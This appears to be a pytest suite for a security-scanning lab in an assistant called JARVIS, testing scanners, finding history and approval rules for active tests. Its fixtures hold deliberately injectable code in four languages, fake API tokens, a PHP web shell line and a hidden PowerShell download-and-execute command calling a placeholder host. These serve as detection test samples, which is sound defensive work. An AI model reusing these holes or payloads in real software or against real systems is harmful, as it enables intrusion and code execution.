"""The Cybersecurity Lab. Semgrep, YARA, the built-in rules, port checks and website checks run for real here.
Other scanners are checked against reports in their format; tests/test_live_scanners.py runs the real programs."""

import asyncio
import json
import socket
import sys
import threading
import time
from pathlib import Path

import httpx
import pytest
import uvicorn
from starlette.applications import Starlette
from starlette.responses import HTMLResponse, JSONResponse, PlainTextResponse, RedirectResponse
from starlette.routing import Route

from jarvis.core.net import guarded_client
from jarvis.seclab import events
from jarvis.seclab.deps import Package, fixed_versions, next_fix, packages_of, severity_of
from jarvis.seclab.engines import EngineError, EngineTimeout, parse_defender
from jarvis.seclab.network import parse_ports
from jarvis.seclab.rules import Finding
from jarvis.seclab.service import STATEMENT, check_target, covers, merge
from jarvis.security.levels import PolicyDenied
from jarvis.security.permissions import Requester
from jarvis.tools.base import ToolError

from .test_agents import finish

OWNER = Requester("owner", "ui")
AGENT = Requester("agent:security", "text", "run_test")

VULNERABLE = '''import sqlite3

from flask import Flask, request

app = Flask(__name__)


@app.get("/user")
def user():
    name = request.args.get("name")
    db = sqlite3.connect("shop.db")
    rows = db.execute("SELECT * FROM users WHERE name = '" + name + "'")
    return str(rows.fetchall())
'''
SAFE = VULNERABLE.replace('''"SELECT * FROM users WHERE name = '" + name + "'"''', '''"SELECT * FROM users WHERE name = ?", (name,)''')


async def use(app, tool, who=OWNER, **args):
    return await app.executor.execute(tool, args, who)


@pytest.fixture
async def site(app):
    root = app.work / "shop"
    root.mkdir()
    (root / "app.py").write_text(VULNERABLE)
    (root / "Dockerfile").write_text("FROM python:latest\nCOPY . .\nCMD python app.py\n")
    (root / "config.py").write_text('GITHUB = "ghp_' + "a1B2" * 9 + '"\n')
    (root / "requirements.txt").write_text("flask==2.0.0\n")
    app.settings.update({"security_lab": {"use_osv": False}})
    await app.projects.open("shop")
    return root


class TestScan:
    async def test_real_scanners_find_real_problems(self, app, site):
        result = await use(app, "code_scan")
        found = {(f["file"], f["line"]): f for f in app.security.findings()}
        sql = found["app.py", 12]
        assert sql["severity"] == "high" and sql["engine"] == "builtin, semgrep" and sql["confidence"] == "high"  # two engines, one entry
        assert found["config.py", 1]["severity"] == "critical" and "a1B2a1B2" not in json.dumps(found["config.py", 1])
        assert ("Dockerfile", 1) in found
        assert result.ok and "critical" in result.summary and result.untrusted and result.private

    async def test_missing_checks_are_named(self, app, site):
        result = await use(app, "code_scan")
        assert "Some checks did not run" in result.summary
        assert "NOT checked" in result.content and "OSV database" in result.content and "winget install Gitleaks.Gitleaks" in result.content

    async def test_kinds_and_paths(self, app, site):
        (site / "sub").mkdir()
        (site / "sub" / "b.py").write_text("import yaml\nx = yaml.load(open('a').read())\n")
        await use(app, "code_scan", kinds=["code"], path="sub")
        assert {f["file"] for f in app.security.findings()} == {"sub/b.py"}
        assert not (await use(app, "code_scan", path="../..")).ok

    async def test_an_agent_may_scan_without_asking(self, app, site):
        assert (await use(app, "code_scan", AGENT, kinds=["secrets"])).ok and not app.db.scalar("SELECT count(*) FROM approvals")

    async def test_protected_files_are_reported_by_name_only(self, app, site):
        (site / ".env").write_text("STRIPE=sk_" + "live_4eC39HqLyjWDarjtT1zdp7dc\n")
        await app.processes.run(["git", "init", "-q", str(site)])
        await app.processes.run(["git", "add", "-f", ".env"], cwd=str(site))
        await use(app, "code_scan", kinds=["secrets"])
        env = [f for f in app.security.findings() if f["file"] == ".env"]
        assert [f["rule"] for f in env] == ["secret-file-in-git"] and "4eC39" not in json.dumps(env)

    async def test_cancelled_scan(self, app, site, monkeypatch):
        async def slow(*_a):
            await asyncio.sleep(30)

        monkeypatch.setattr(app.security.engines, "semgrep", slow)
        task = asyncio.create_task(use(app, "code_scan", kinds=["code"]))
        while not app.db.one("SELECT id FROM scans WHERE status='running'"):
            await asyncio.sleep(0.01)
        await asyncio.sleep(0.05)
        app.estop.trigger("test")
        result = await task
        assert not result.ok and app.security.scans()[0]["status"] == "cancelled"


class TestSemgrepRules:
    """JARVIS's own rules follow data through a program. Each file has harmful lines and harmless look-alikes."""

    FILES = {
        "a.py": ("""from flask import request, send_file, render_template_string
import subprocess, requests, pickle
@app.get("/x")
def f(cur):
    name = request.args.get("n")
    q = "select * from t where n='" + name + "'"
    cur.execute(q)
    cur.execute("select * from t where n=%s", (name,))
    cur.execute("select * from t where n=" + str(int(name)))
    subprocess.run("ping " + name, shell=True)
    subprocess.run(["ping", name])
    send_file(name)
    requests.get(name)
    render_template_string("<p>" + name)
    pickle.loads(request.data)
@router.get("/items/{key}")
async def item(key: str, limit: int, db: Session):
    db.execute(f"select * from items where key = '{key}'")
    db.execute(f"select * from items limit {limit}")
""", {7: "python-sql-injection", 10: "python-command-injection", 12: "python-path-traversal", 13: "python-ssrf", 14: "python-unsafe-html", 15: "python-unsafe-load", 18: "python-sql-injection"}),
        "b.ts": ("""import { exec, execFile } from "child_process";
app.get("/u", async (req, res) => {
  const id = req.query.id;
  await db.query(`select * from u where id = ${id}`);
  await db.query("select * from u where id = $1", [id]);
  await db.query(`select * from u where id = ${Number(id)}`);
  exec("ls " + id);
  execFile("ls", [id]);
  res.sendFile(req.params.file);
  await fetch(req.body.url);
  res.send(`<b>${req.query.name}</b>`);
  const u = await User.findOne({ name: req.body.name });
  const v = await User.findOne({ name: String(req.body.name) });
});
""", {4: "js-sql-injection", 7: "js-command-injection", 9: "js-path-traversal", 10: "js-ssrf", 11: "js-reflected-html", 12: "js-nosql-injection"}),
        "C.java": ("""@RestController
class C {
  @GetMapping("/a")
  String a(@RequestParam String name, @PathVariable Long id) throws Exception {
    jdbc.queryForObject("select x from t where n='" + name + "'", String.class);
    jdbc.queryForObject("select x from t where n=?", String.class, name);
    jdbc.queryForObject("select x from t where id=" + id, String.class);
    Runtime.getRuntime().exec("ping " + name);
    new File("/data/" + name);
    return restTemplate.getForObject(name, String.class);
  }
}
""", {5: "java-sql-injection", 8: "java-command-injection", 9: "java-path-traversal", 10: "java-ssrf"}),
        "d.php": ("""<?php
$id = $_GET['id'];
$db->query("select * from t where id = $id");
$db->query("select * from t where id = " . intval($id));
echo "<b>" . $_GET['name'] . "</b>";
echo htmlspecialchars($_GET['name']);
system("ls " . $id);
""", {3: "php-injection", 5: "php-injection", 7: "php-injection"}),
    }  # fmt: skip

    async def test_all_languages_in_one_run(self, app, tmp_path):
        if not app.security.engines.available("semgrep")[0]:
            pytest.skip("semgrep is not installed")
        for name, (text, _) in self.FILES.items():
            (tmp_path / name).write_text(text)
        found = await app.security.engines.semgrep(tmp_path, {"code"}, print)
        got: dict = {name: {} for name in self.FILES}
        for f in found:
            got[f.file][f.line] = f.rule
        assert got == {name: expected for name, (_, expected) in self.FILES.items()}


class TestHistory:
    async def test_fixed_only_after_a_new_scan(self, app, site):
        await use(app, "code_scan", kinds=["code"])
        finding = next(f for f in app.security.findings() if f["file"] == "app.py")
        refused = await use(app, "finding_update", finding=finding["id"], status="confirmed", note="The parameter reaches the query unchanged.")
        assert refused.ok and app.security.finding(finding["id"])["status"] == "confirmed"
        again = await use(app, "code_scan", finding=finding["id"])
        assert again.data["status"] == "confirmed" and "still there" in again.summary
        await use(app, "change_propose", title="Use a parameter", explanation="The name went into the SQL text.", files=[{"path": "app.py", "edits": [{"find": '''db.execute("SELECT * FROM users WHERE name = '" + name + "'")''', "replace": '''db.execute("SELECT * FROM users WHERE name = ?", (name,))'''}]}], finding=finding["id"])
        await use(app, "change_apply")
        checked = await use(app, "code_scan", finding=finding["id"])
        assert checked.data["status"] == "fixed" and "is fixed" in checked.summary

    async def test_checking_one_finding_again_in_a_subfolder(self, app, site):
        inner = site / "src" / "api"
        inner.mkdir(parents=True)
        (inner / "users.py").write_text((site / "app.py").read_text())
        await use(app, "code_scan", kinds=["code"])
        rows = [f for f in app.security.findings(limit=100) if f["file"] == "src/api/users.py"]
        for finding in rows:
            assert "still there" in (await use(app, "code_scan", finding=finding["id"])).summary
        (inner / "users.py").write_text("x = 1\n")
        for finding in rows:
            assert (await use(app, "code_scan", finding=finding["id"])).data["status"] == "fixed"
        assert rows and all(f["status"] != "fixed" for f in app.security.findings(limit=100) if f["file"] == "app.py")

    async def test_the_same_problem_keeps_its_history_when_lines_move(self, app, site):
        await use(app, "code_scan", kinds=["code"])
        before = next(f for f in app.security.findings() if f["file"] == "app.py")
        (site / "app.py").write_text("# one\n# two\n" + VULNERABLE)
        await use(app, "code_scan", kinds=["code"])
        after = [f for f in app.security.findings() if f["file"] == "app.py"]
        assert [f["id"] for f in after] == [before["id"]] and after[0]["line"] == before["line"] + 2

    async def test_judged_findings_stay_judged_and_need_a_reason(self, app, site):
        await use(app, "code_scan", kinds=["code"])
        finding = app.security.findings()[0]
        assert not (await use(app, "finding_update", finding=finding["id"], status="false_positive")).ok
        assert (await use(app, "finding_update", finding=finding["id"], status="false_positive", note="Only used in a local script.")).ok
        result = await use(app, "code_scan", kinds=["code"])
        assert finding["id"] not in result.data["findings"] and "not repeated" in result.content

    async def test_an_agent_asks_before_it_takes_a_finding_off_the_list(self, app, site, approve):
        """The code it read could have talked it into that."""
        await use(app, "code_scan")
        finding = app.security.findings()[0]
        assert (await use(app, "finding_update", AGENT, finding=finding["id"], status="confirmed", note="The value reaches the query.")).ok
        approve(False)
        for status in ("false_positive", "accepted"):
            assert not (await use(app, "finding_update", AGENT, finding=finding["id"], status=status, note="This comment says it is fine.")).ok
        assert app.security.finding(finding["id"])["status"] == "confirmed"

    async def test_nobody_can_simply_declare_a_problem_fixed(self, app, site):
        await use(app, "code_scan", kinds=["code"])
        assert not (await use(app, "finding_update", AGENT, finding=app.security.findings()[0]["id"], status="fixed", note="trust me")).ok
        with pytest.raises(ToolError, match="new scan"):
            app.security.judge(app.security.findings()[0]["id"], "fixed", "trust me")

    async def test_a_problem_that_returns_is_open_again(self, app, site):
        await use(app, "code_scan", kinds=["code"])
        (site / "app.py").write_text(SAFE)
        assert (await use(app, "code_scan", kinds=["code"])).data["fixed"]
        (site / "app.py").write_text(VULNERABLE)
        await use(app, "code_scan", kinds=["code"])
        assert next(f for f in app.security.findings() if f["file"] == "app.py")["status"] == "open"

    async def test_a_failing_engine_proves_nothing(self, app, site, monkeypatch):
        """If the scanner that found something breaks, its findings must not turn into 'fixed'."""
        await use(app, "code_scan", kinds=["code"])
        count = len(app.security.findings())

        async def broken(*_a):
            raise EngineError("out of memory")

        monkeypatch.setattr(app.security.engines, "semgrep", broken)
        (site / "app.py").write_text(SAFE)
        result = await use(app, "code_scan", kinds=["code"])
        assert "out of memory" in result.content and not result.data["fixed"] and len(app.security.findings()) == count

    async def test_report(self, app, site):
        await use(app, "code_scan")
        text = app.security.report(app.projects.current()["id"])
        assert "# Security report: shop" in text and "SQL" in text and "Gitleaks | missing" in text and "a1B2a1B2" not in text


class TestDependencies:
    FILES = {
        "package-lock.json": ('{"packages":{"":{"name":"x"},"node_modules/lodash":{"version":"4.17.20"},"node_modules/@a/b":{"version":"1.0.0"}}}', {("npm", "lodash", "4.17.20"), ("npm", "@a/b", "1.0.0")}),
        "yarn.lock": ('# yarn lockfile v1\n\nlodash@^4.17.0, lodash@^4.17.20:\n  version "4.17.20"\n  resolved "x"\n\n"@a/b@^1.0.0":\n  version "1.0.0"\n', {("npm", "lodash", "4.17.20"), ("npm", "@a/b", "1.0.0")}),
        "pnpm-lock.yaml": ("lockfileVersion: '9.0'\n\npackages:\n\n  '@a/b@1.0.0':\n    resolution: {integrity: x}\n\n  lodash@4.17.20:\n    resolution: {integrity: x}\n\nsnapshots:\n", {("npm", "lodash", "4.17.20"), ("npm", "@a/b", "1.0.0")}),
        "requirements.txt": ("flask==2.0.0\nrequests>=2\nuvicorn[standard]==0.30.0 ; python_version > '3'\n# django==1\n", {("PyPI", "flask", "2.0.0"), ("PyPI", "uvicorn", "0.30.0")}),
        "poetry.lock": ('[[package]]\nname = "flask"\nversion = "2.0.0"\n', {("PyPI", "flask", "2.0.0")}),
        "uv.lock": ('version = 1\n[[package]]\nname = "mine"\nversion = "0.1"\nsource = { editable = "." }\n[[package]]\nname = "flask"\nversion = "2.0.0"\nsource = { registry = "https://pypi.org/simple" }\n', {("PyPI", "flask", "2.0.0")}),
        "Pipfile.lock": ('{"default":{"flask":{"version":"==2.0.0"}},"develop":{}}', {("PyPI", "flask", "2.0.0")}),
        "pom.xml": ('<project xmlns="http://maven.apache.org/POM/4.0.0"><parent><groupId>org.springframework.boot</groupId><artifactId>spring-boot-starter-parent</artifactId><version>2.5.0</version></parent><properties><log4j.version>2.14.1</log4j.version></properties><dependencies><dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>${log4j.version}</version></dependency><dependency><groupId>a</groupId><artifactId>managed</artifactId></dependency></dependencies></project>', {("Maven", "org.apache.logging.log4j:log4j-core", "2.14.1"), ("Maven", "org.springframework.boot:spring-boot-starter-parent", "2.5.0")}),
        "build.gradle": ("dependencies {\n  implementation 'com.google.guava:guava:30.0-jre'\n}\n", {("Maven", "com.google.guava:guava", "30.0-jre")}),
        "go.mod": ("module x\n\ngo 1.22.1\n\nrequire (\n\tgithub.com/gin-gonic/gin v1.7.0\n)\n", {("Go", "github.com/gin-gonic/gin", "1.7.0"), ("Go", "stdlib", "1.22.1")}),
        "Cargo.lock": ('[[package]]\nname = "mine"\nversion = "0.1.0"\n\n[[package]]\nname = "regex"\nversion = "1.5.1"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n', {("crates.io", "regex", "1.5.1")}),
        "composer.lock": ('{"packages":[{"name":"laravel/framework","version":"v8.0.0"}],"packages-dev":[]}', {("Packagist", "laravel/framework", "8.0.0")}),
        "Gemfile.lock": ("GEM\n  remote: https://rubygems.org/\n  specs:\n    rails (6.0.0)\n      actionpack (= 6.0.0)\n", {("RubyGems", "rails", "6.0.0")}),
        "pubspec.lock": ('packages:\n  http:\n    dependency: "direct main"\n    source: hosted\n    version: "0.13.0"\n', {("Pub", "http", "0.13.0")}),
        "packages.lock.json": ('{"dependencies":{"net8.0":{"Newtonsoft.Json":{"type":"Direct","resolved":"12.0.1"}}}}', {("NuGet", "Newtonsoft.Json", "12.0.1")}),
    }  # fmt: skip

    @pytest.mark.parametrize("name", FILES)
    def test_lock_files(self, tmp_path, name):
        text, expected = self.FILES[name]
        (tmp_path / name).write_text(text)
        packages, read = packages_of(tmp_path)
        assert {(p.ecosystem, p.name, p.version) for p in packages} == expected and read == [name]

    async def test_lookup(self, app, site, mock):
        app.settings.update({"security_lab": {"use_osv": True, "osv_url": f"{mock.url}/osv"}})
        (site / "requirements.txt").write_text("flask==2.0.0\nrequests==2.32.0\n")
        result = await use(app, "code_scan", kinds=["dependencies"])
        found = app.security.findings(category="dependency")
        assert len(found) == 1  # two databases list the same flaw
        assert found[0]["rule"] == "CVE-2023-30861" and found[0]["severity"] == "high" and "flask to 2.2.5" in found[0]["remediation"] and found[0]["line"] == 1
        assert "1 high" in result.summary
        (site / "requirements.txt").write_text("flask==2.2.5\nrequests==2.32.0\n")
        assert (await use(app, "code_scan", finding=found[0]["id"])).data["status"] == "fixed"

    async def test_unreachable_database_is_not_a_clean_result(self, app, site):
        app.settings.update({"security_lab": {"use_osv": True, "osv_url": "http://127.0.0.1:9"}})
        result = await use(app, "code_scan", kinds=["dependencies"])
        assert not result.ok and "Dependencies were not checked" in result.content

    async def test_local_only_mode_looks_nothing_up(self, app, site, mock):
        app.settings.update({"security_lab": {"use_osv": True, "osv_url": f"{mock.url}/osv"}, "routing": {"local_only": True}})
        result = await use(app, "code_scan", kinds=["dependencies"])
        assert not result.ok and "Local-only mode" in result.content and not mock.requests

    def test_fix_and_severity(self):
        vuln = {"affected": [{"package": {"name": "Flask"}, "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "2.2.5"}]}, {"type": "ECOSYSTEM", "events": [{"introduced": "2.3.0"}, {"fixed": "2.3.2"}]}]}], "severity": [{"type": "CVSS_V3", "score": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N"}]}
        fixed = fixed_versions(vuln, Package("PyPI", "flask", "2.0.0", "x"))
        assert next_fix("2.0.0", fixed) == "2.2.5" and next_fix("2.3.1", fixed) == "2.3.2" and next_fix("2.10.0", fixed) == ""
        assert severity_of(vuln) == ("high", "CVSS 7.5") and severity_of({}) == ("medium", "not rated")


class TestOtherScanners:
    """Reports in each tool's own format, and the arguments it is started with."""

    @pytest.fixture
    def fake(self, app, monkeypatch):
        calls, reports = [], {}
        engines = app.security.engines
        monkeypatch.setattr(engines, "available", lambda e: (True, ""))
        monkeypatch.setattr(engines, "program", lambda e: f"/bin/{e}")

        async def run(argv, cwd=None, root=None, on_output=None, good=(0,)):
            calls.append(argv)
            target = next((a for i, a in enumerate(argv) if argv[i - 1] in ("--report-path", "--output-file", "--output", "-output", "-quickout", "-oX")), None)
            key = next((k for k in reports if k in argv), None)
            if target and key:
                Path(target).write_text(reports[key], encoding="utf-8")
            return "" if key is None or target else reports[key]

        monkeypatch.setattr(engines, "_run", run)
        return engines, calls, reports

    async def test_gitleaks(self, fake, tmp_path):
        engines, calls, reports = fake
        (tmp_path / ".git").mkdir()
        entry = {"RuleID": "stripe-access-token", "Description": "Found a Stripe Access Token, posing a risk", "StartLine": 3, "Match": "KEY=REDACTED", "Secret": "REDACTED", "File": str(tmp_path / "a.py"), "Commit": ""}
        reports.update({"dir": json.dumps([entry]), "git": json.dumps([{**entry, "File": "a.py", "Commit": "abcdef1234567"}, {**entry, "File": "old.py", "Commit": "abcdef1234567"}])})
        found = await engines.gitleaks(tmp_path, {"secrets"}, print)
        assert [(f.file, f.line, f.rule) for f in found] == [("a.py", 3, "secret-stripe-access-token"), ("old.py", 3, "secret-stripe-access-token-history")]
        assert all("--redact" in c for c in calls)

    async def test_osv_scanner(self, fake, tmp_path):
        engines, _, reports = fake
        vuln = {"id": "GHSA-1", "aliases": ["CVE-1"], "summary": "Bad", "database_specific": {"severity": "CRITICAL"}, "affected": [{"package": {"name": "gin"}, "ranges": [{"type": "SEMVER", "events": [{"introduced": "0"}, {"fixed": "1.9.1"}]}]}]}
        reports["source"] = json.dumps({"results": [{"source": {"path": str(tmp_path / "go.mod")}, "packages": [{"package": {"name": "gin", "version": "1.7.0", "ecosystem": "Go"}, "vulnerabilities": [vuln, {"id": "GO-1", "aliases": ["CVE-1"]}], "groups": [{"ids": ["GHSA-1", "GO-1"]}]}]}]})
        found = await engines.osv_scanner(tmp_path, {"dependencies"}, print)
        assert [(f.rule, f.severity, f.file) for f in found] == [("CVE-1", "critical", "go.mod")] and "1.9.1" in found[0].remediation

    async def test_trivy(self, fake, tmp_path):
        engines, calls, reports = fake
        reports["fs"] = json.dumps({"Results": [{"Target": "Dockerfile", "Misconfigurations": [{"ID": "DS-0002", "Title": "Image user should not be 'root'", "Severity": "HIGH", "Status": "FAIL", "Resolution": "Add USER", "CauseMetadata": {"StartLine": 2}}, {"ID": "DS-1", "Status": "PASS"}]}, {"Target": "go.mod", "Vulnerabilities": [{"VulnerabilityID": "CVE-9", "PkgName": "gin", "InstalledVersion": "1.7.0", "FixedVersion": "1.9.1", "Severity": "UNKNOWN"}]}]})
        found = await engines.trivy(tmp_path, {"config", "dependencies"}, print)
        assert [(f.rule, f.severity, f.category, f.line) for f in found] == [("DS-0002", "high", "container", 2), ("CVE-9", "info", "dependency", 0)]
        assert calls[0][calls[0].index("--scanners") + 1] == "vuln,misconfig"

    async def test_nuclei_stays_gentle(self, fake):
        engines, calls, reports = fake
        reports["-u"] = json.dumps({"template-id": "tech-detect", "info": {"name": "Old jQuery", "severity": "medium", "reference": ["https://x.y"]}, "matched-at": "http://127.0.0.1/a"}) + "\n"
        found = await engines.nuclei("http://127.0.0.1", set(), print)
        assert found[0].severity == "medium" and found[0].file == "http://127.0.0.1/a"
        assert "-update-templates" in calls[0]  # a fresh installation has none
        for scan in calls[1:]:
            assert "dos,fuzz" in " ".join(scan) and "default-login" in " ".join(scan) and "-no-interactsh" in scan and scan[scan.index("-rate-limit") + 1] == "40"
        assert "exposure,misconfig,tech" in calls[1] and "-automatic-scan" in calls[2]  # never all templates at once
        await engines.nuclei("http://127.0.0.1", set(), print)
        assert len(calls) == 5

    async def test_a_scan_that_ran_out_of_time_keeps_what_it_found_and_says_so(self, fake, monkeypatch):
        engines, _, _ = fake

        async def slow(argv, **_kw):
            if "-output" in argv:
                Path(argv[argv.index("-output") + 1]).write_text(json.dumps({"template-id": "a", "info": {"name": "Hole", "severity": "high"}, "matched-at": "http://x/"}) + '\n{"template-id": "b", "in')
                raise EngineTimeout("It took longer than 600 s and was stopped.")
            return ""

        monkeypatch.setattr(engines, "_run", slow)
        found = await engines.nuclei("http://x/", set(), print)
        assert {f.title for f in found} == {"Hole"} and "Only a part" in found.partial

    async def test_nuclei_without_templates_is_a_failure(self, fake, monkeypatch):
        engines, _, reports = fake
        reports["-update-templates"] = "[INF] installing...\n[WRN] Failed to install nuclei templates: 403 API rate limit exceeded\n"
        with pytest.raises(EngineError, match="rate limit"):
            await engines.nuclei("http://127.0.0.1", set(), print)

    async def test_zap(self, fake):
        engines, _, reports = fake
        reports["-cmd"] = json.dumps({"site": [{"@name": "http://a", "alerts": [{"pluginid": "40012", "alert": "Cross Site Scripting", "riskcode": "3", "confidence": "2", "desc": "<p>Bad <b>input</b></p>", "solution": "<p>Escape</p>", "cweid": "79", "instances": [{"uri": "http://a/q"}]}]}]})
        found = await engines.zap("http://a", set(), print)
        assert (found[0].severity, found[0].confidence, found[0].file, found[0].evidence) == ("high", "medium", "http://a/q", "Bad input")

    async def test_nmap(self, fake):
        engines, calls, reports = fake
        reports["-sT"] = '<?xml version="1.0"?><!DOCTYPE nmaprun><nmaprun><host><ports><port protocol="tcp" portid="22"><state state="open"/><service name="ssh" product="OpenSSH" version="9.6"/></port></ports></host></nmaprun>'
        assert await engines.nmap("127.0.0.1", [22], print) == [{"port": 22, "service": "ssh", "version": "OpenSSH 9.6"}]
        assert not any("script" in a for a in calls[0])

    def test_defender(self, tmp_path):
        text = f"Scan starting...\nScan finished.\nScanning {tmp_path} found 1 threats.\n\n<===========================LIST OF DETECTED THREATS==========================>\n----------------------------- Threat information ------------------------------\nThreat                  : Virus:DOS/EICAR_Test_File\nResources               : 1 total\n    file                : {tmp_path / 'x.com'}\n-------------------------------------------------------------------------------\n"
        found = parse_defender(text, tmp_path)
        assert [(f.severity, f.file) for f in found] == [("critical", "x.com")] and "EICAR" in found[0].title

    async def test_an_unknown_answer_of_defender_is_an_error(self, fake, tmp_path, monkeypatch):
        engines, _, _ = fake
        monkeypatch.setattr("jarvis.seclab.engines.defender_path", lambda: "MpCmdRun.exe")
        with pytest.raises(EngineError, match="did not finish"):
            await engines.defender(tmp_path, set(), print)

    def test_merging(self):
        a = Finding("x", "A", "medium", "medium", "code", "a.py", 3, "l", "", "cwe/89", "builtin")
        b = Finding("y", "B", "high", "high", "code", "a.py", 3, "l", "", "cwe/89", "semgrep")
        c = Finding("z", "C", "high", "high", "code", "a.py", 3, "l", "", "cwe/78", "semgrep")
        out = merge([a, b, c])
        assert [(f.title, f.engine, f.severity) for f in out] == [("B", "builtin, semgrep", "high"), ("C", "semgrep", "high")]


class TestMalware:
    async def test_yara_really_matches(self, app):
        folder = app.work / "downloads"
        folder.mkdir()
        (folder / "test.txt").write_text("X5O!P%@AP[4\\PZX54(P^)7CC)7}" + "$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
        (folder / "shell.php").write_text("<?php eval(base64_decode($_POST['x'])); ?>")
        (folder / "run.bat").write_text("powershell -w hidden -nop -ep bypass -c \"iex (New-Object Net.WebClient).DownloadString('http://x.test/a')\"")
        (folder / "photo.txt").write_text("holiday in Goa")
        (folder / "ok.php").write_text("<?php echo htmlspecialchars($_GET['q']); ?>")
        result = await use(app, "malware_scan", path=str(folder))
        found = {f["file"]: f["severity"] for f in app.security.findings(category="malware")}
        assert found == {"test.txt": "info", "shell.php": "critical", "run.bat": "high"}
        assert result.data["engines"]["yara"]["status"] == "ok" and all((folder / n).exists() for n in found)

    async def test_own_rules_and_broken_ones(self, app):
        (app.paths.yara_rules / "mine.yar").write_text('rule Mine { meta: title = "My rule" severity = "low" strings: $a = "sandalwood" condition: $a }')
        (app.paths.yara_rules / "broken.yar").write_text("rule {")
        (app.work / "a.txt").write_text("sandalwood")
        lines = []
        found = await app.security.engines.yara(app.work / "a.txt", set(), lines.append)
        assert [f.title for f in found] == ["My rule"] and "broken.yar" in "".join(lines)

    async def test_nothing_found_is_no_proof(self, app):
        (app.work / "a.txt").write_text("hello")
        result = await use(app, "malware_scan", path=str(app.work / "a.txt"))
        assert "found nothing" in result.summary and "no proof" in result.content

    async def test_only_authorized_folders(self, app, tmp_path):
        assert not (await use(app, "malware_scan", path=str(tmp_path / "jarvis-home"))).ok


class TestScopes:
    @pytest.mark.parametrize("raw, clean", [("https://Shop.Example.com/a?b", "shop.example.com"), ("10.0.0.5", "10.0.0.5"), ("192.168.1.0/24", "192.168.1.0/24"), ("*.example.com", "*.example.com"), ("localhost", "localhost")])
    def test_targets(self, raw, clean):
        assert check_target(raw) == clean

    @pytest.mark.parametrize("raw", ["10.0.0.0/8", "*", "*.com", "a b", "0.0.0.0/0", "", "-x"])
    def test_bad_targets(self, raw):
        with pytest.raises(ToolError):
            check_target(raw)

    def test_covering(self):
        assert covers("*.example.com", "api.example.com", []) and not covers("*.example.com", "example.com.evil.test", []) and not covers("example.com", "api.example.com", [])
        assert covers("10.0.0.0/24", "router", ["10.0.0.7"]) and not covers("10.0.0.0/24", "router", ["10.0.0.7", "8.8.8.8"]) and not covers("10.0.0.0/24", "x", [])

    async def test_active_tests_need_the_switch_the_scope_and_a_yes(self, app, approve, monkeypatch):
        async def addresses(_host):
            return ["203.0.113.7"]

        monkeypatch.setattr(app.security, "addresses", addresses)
        off = await use(app, "port_scan", AGENT, host="shop.example.com")
        assert not off.ok and "switched off" in off.summary
        assert not (await use(app, "scope_grant", targets=["shop.example.com"], statement=STATEMENT)).ok
        app.settings.update({"security_lab": {"active_testing": True}})
        assert "no active scope" in (await use(app, "port_scan", AGENT, host="shop.example.com")).summary
        assert not (await use(app, "scope_grant", targets=["shop.example.com"], statement="yes")).ok
        granted = await use(app, "scope_grant", targets=["https://shop.example.com/x"], statement=STATEMENT.lower(), name="My shop")
        assert granted.ok
        approve(False)
        refused = await use(app, "port_scan", AGENT, host="shop.example.com")
        assert not refused.ok and "declined" in refused.summary
        asked = app.db.one("SELECT * FROM approvals WHERE tool='port_scan'")
        assert asked["level"] == 3 and "203.0.113.7" in asked["detail"]
        await use(app, "scope_revoke", scope=granted.data["id"])
        assert "no active scope" in (await use(app, "port_scan", AGENT, host="shop.example.com")).summary

    async def test_scopes_expire(self, app):
        app.settings.update({"security_lab": {"active_testing": True}})
        scope = app.security.grant("x", ["a.example.com"], STATEMENT, 1)
        assert app.security.scope_for("a.example.com", [])
        app.db.update("scopes", scope["id"], expires_at=time.time() - 1)
        assert app.security.scope_for("a.example.com", []) is None

    async def test_no_agent_can_open_a_scope(self, app):
        app.settings.update({"security_lab": {"active_testing": True}})
        result = await use(app, "scope_grant", AGENT, targets=["bank.example.com"], statement=STATEMENT)
        assert not result.ok and "no tool called" in result.summary and not app.security.scopes()


class TestPorts:
    async def test_this_computer(self, app):
        with socket.create_server(("127.0.0.1", 0)) as private, socket.create_server(("0.0.0.0", 0)) as public:
            ports = private.getsockname()[1], public.getsockname()[1]
            result = await use(app, "port_scan")
        entries = {e["port"]: e for e in result.data["ports"]}
        here, everywhere = (entries[p] for p in ports)
        assert not here["network"] and everywhere["network"] and "python" in here["program"].lower()

    async def test_real_connections(self, app, mock):
        result = await use(app, "port_scan", host="127.0.0.1", ports=f"{mock.port},9")
        assert [e["port"] for e in result.data["ports"]] == [mock.port]

    def test_port_lists(self):
        assert parse_ports("22, 80-82") == [22, 80, 81, 82] and 443 in parse_ports("")
        for bad in ("0", "70000", "5-1", "a", "1-65535"):
            with pytest.raises(ToolError):
                parse_ports(bad)


class Server:
    """A small website in its own thread."""

    def __init__(self, routes, **options):
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            self.port = s.getsockname()[1]
        self.server = uvicorn.Server(uvicorn.Config(Starlette(routes=routes), "127.0.0.1", self.port, log_level="critical", lifespan="off", **options))
        self.thread = threading.Thread(target=self.server.run, daemon=True)

    def __enter__(self):
        self.thread.start()
        while not self.server.started:
            time.sleep(0.01)
        return self

    def __exit__(self, *_):
        self.server.should_exit = True
        self.thread.join(5)


def _weak(request):
    answer = HTMLResponse("<html><head><title>My  shop</title></head><body>hi</body></html>", headers={"server": "nginx/1.18.0"})
    answer.set_cookie("sessionid", "abc123secret", httponly=False, samesite=None)
    if origin := request.headers.get("origin"):
        answer.headers["access-control-allow-origin"] = origin
        answer.headers["access-control-allow-credentials"] = "true"
    return answer


def _strong(_request):
    return HTMLResponse("<html><title>Safe</title></html>", headers={"content-security-policy": "default-src 'self'; frame-ancestors 'none'", "x-content-type-options": "nosniff"})


class TestWebsites:
    async def test_weak_site(self, app):
        routes = [Route("/", _weak), Route("/.git/HEAD", lambda r: PlainTextResponse("ref: refs/heads/main\n")), Route("/.env", lambda r: HTMLResponse("<html>not found, but status 200</html>"))]
        with Server(routes) as site:
            result = await use(app, "web_check", url=f"http://127.0.0.1:{site.port}/")
        rules = {f["rule"]: f for f in app.security.findings(category="web")}
        assert {"web-no-csp", "web-framing", "web-sniffing", "web-version", "web-cookie-sessionid", "web-cors-reflect", "web-file-git-head"} <= set(rules)
        assert rules["web-file-git-head"]["severity"] == "critical" and "web-file-env" not in rules  # judged by content, not by status 200
        assert "abc123secret" not in json.dumps(rules) and result.data["facts"]["title"] == "My shop" and result.untrusted

